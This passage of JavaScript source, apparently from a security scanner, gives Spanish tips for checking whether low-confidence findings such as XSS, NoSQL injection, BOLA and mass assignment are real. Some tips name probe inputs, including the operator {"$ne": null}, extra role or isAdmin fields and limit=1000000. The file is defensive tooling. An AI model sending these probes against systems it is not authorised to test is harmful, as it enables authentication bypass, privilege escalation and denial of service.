  const story = (en ? STORY_EN : STORY)[f.rule] || {};
  return { plain: PLAIN[f.rule] || '', attack: story.attack || '', impact: story.impact || '', code, refs: e.refs || [] };
}

/**
 * Detecciones orientativas (confianza baja): cómo saber si el aviso es real.
 * Una o dos frases con algo concreto que mirar o probar. Las pruebas exigen una por regla de confianza baja.
 */
const CHECK_ES = {
  'secret-entropy': 'Buscar ese valor en el panel del servicio al que pertenece. Si existe allí, es un secreto real; si es un identificador público, un resumen (hash) o un dato de prueba, el aviso se puede ignorar.',
  'ac-php-include-var': 'Buscar de dónde sale la variable que se incluye. Si su valor sale de una lista fija controlada por la aplicación (por ejemplo, un array de páginas permitidas), es seguro; si puede venir de la URL, de un formulario o de una cookie, es un problema real.',
  'inj-cmd-java': 'Revisar qué se pasa a exec(). Si es un comando fijo, sin nada que venga del usuario ni del exterior, no hay riesgo; si alguna parte del comando se construye con datos externos, es un problema real.',
  'xss-insertadjacent': 'Comprobar de dónde sale el contenido que se inserta. Si es HTML fijo, escrito en el propio código y sin datos de usuarios, es seguro; si incluye algo que ha escrito un usuario o que llega del servidor sin escapar, es un problema real.',
  'xss-document-write': 'Revisar qué se escribe. Un texto fijo o un script de una dirección de confianza no es peligroso; si incluye datos de la URL (location, parámetros) o algo que escribe el usuario, sí lo es.',
  'xss-template-safe': 'Comprobar qué contenido se marca como seguro. Si es HTML que genera el propio código, no hay problema; si contiene algo que ha escrito un usuario (un comentario, un nombre, un mensaje), es un problema real.',
  'xss-ruby': 'Comprobar qué contenido se muestra sin escapar. Si es HTML que genera el propio código, no hay problema; si contiene algo que ha escrito un usuario (un comentario, un nombre, un mensaje), es un problema real.',
  'inj-nosql': 'Revisar si antes de la consulta se valida la petición (con un esquema o copiando solo los campos esperados). Si llega sin validar, se pueden enviar operadores como {"$ne": null} en lugar de un valor, y eso sí es un problema real.',
  'cfg-cors-default': 'Si la API es pública y no usa cookies ni sesiones (por ejemplo, datos abiertos), aceptar cualquier origen es razonable. Si los usuarios inician sesión, conviene limitar los orígenes a los dominios propios.',
  'crypto-http': 'Probar la dirección cambiando http:// por https://. Si funciona, basta con cambiarla. Si es una dirección de ejemplo o de documentación, o un identificador que nunca se visita (como los de los esquemas XML), el aviso se puede ignorar.',
  'auth-jwt-decode-js': 'Buscar si el token se verifica con jwt.verify() antes de llegar aquí, por ejemplo en un middleware de otro archivo. Si se verifica antes, decode() solo lee los datos y no hay problema; si no, cualquiera puede fabricar un token.',
  'int-java-deser': 'Revisar de dónde vienen los datos que se leen. Si son archivos que solo crea la propia aplicación, el riesgo es bajo; si llegan por la red, en una petición o en un archivo que puede subir un usuario, es un problema real.',
  'log-sensitive': 'Revisar qué se escribe exactamente. Si solo aparece la palabra (por ejemplo, «contraseña incorrecta»), no hay problema; si se escribe el valor de la contraseña o del token, es un problema real.',
  'mob-webview-js-bridge': 'Comprobar qué páginas carga esa WebView. Si solo muestra contenido propio incluido en la app, el riesgo es bajo; si puede abrir páginas de Internet, cualquiera de ellas podría usar las funciones expuestas.',
  'mob-insecure-storage': 'Revisar qué se guarda. Si es una preferencia y solo el nombre confunde (por ejemplo, si el usuario ya vio la bienvenida), no hay problema; si se guarda el valor de un token, una contraseña o un PIN, debería ir al almacén seguro del sistema (Keychain o Keystore).',
  'api-mass-assign-js': 'Comprobar si la petición se valida antes con un esquema que solo admita los campos esperados. Si no, probar a enviar un campo extra como role o isAdmin: si se guarda, es un problema real.',
  'api-unbounded-limit': 'Buscar si ese número tiene un máximo (por ejemplo, Math.min(limit, 100)). Si lo tiene, no hay problema; si no, probar a pedir limit=1000000 y medir cuánto tarda la respuesta.',
  'api-admin-no-auth': 'Revisar si los permisos se comprueban para todo el grupo de rutas (por ejemplo, con router.use(requireAdmin)) o en el servidor web que hay delante. Si es así, la ruta está protegida aunque aquí no se vea.',
  'api-bola-js': 'Comprobar si, después de buscar el registro, se verifica que pertenece al usuario que ha iniciado sesión (o si la consulta ya filtra por él). Probar a pedir el id de un registro de otro usuario: si se obtiene, es un problema real.',
  'api-bola-py': 'Comprobar si, después de buscar el registro, se verifica que pertenece al usuario que ha iniciado sesión (o si la consulta ya filtra por él). Probar a pedir el id de un registro de otro usuario: si se obtiene, es un problema real.',
  'repo-no-helmet': 'Si las cabeceras de seguridad las añade otra pieza (un proxy como Nginx, Cloudflare o la plataforma de alojamiento), helmet no es necesario. Se puede comprobar analizando la web publicada en securityheaders.com.',
  'repo-no-rate-limit': 'Si el límite lo aplica otra pieza (un proxy, un servicio de inicio de sesión externo o la plataforma de alojamiento), no hace falta en el código. Se puede comprobar intentando entrar muchas veces seguidas con una contraseña incorrecta.',
  'web-csp-unknown': 'Analizar la web en securityheaders.com: si en las cabeceras aparece Content-Security-Policy, la web ya tiene CSP y el aviso se puede ignorar.',
  'api-graphql-no-limits': 'Si el servidor de GraphQL trae límites activados por defecto, o se configuran fuera del código, no hay problema. Se puede comprobar enviando una consulta muy anidada: si el servidor la rechaza, está protegido.',
};
export const CHECK = en ? CHECK_EN : CHECK_ES;
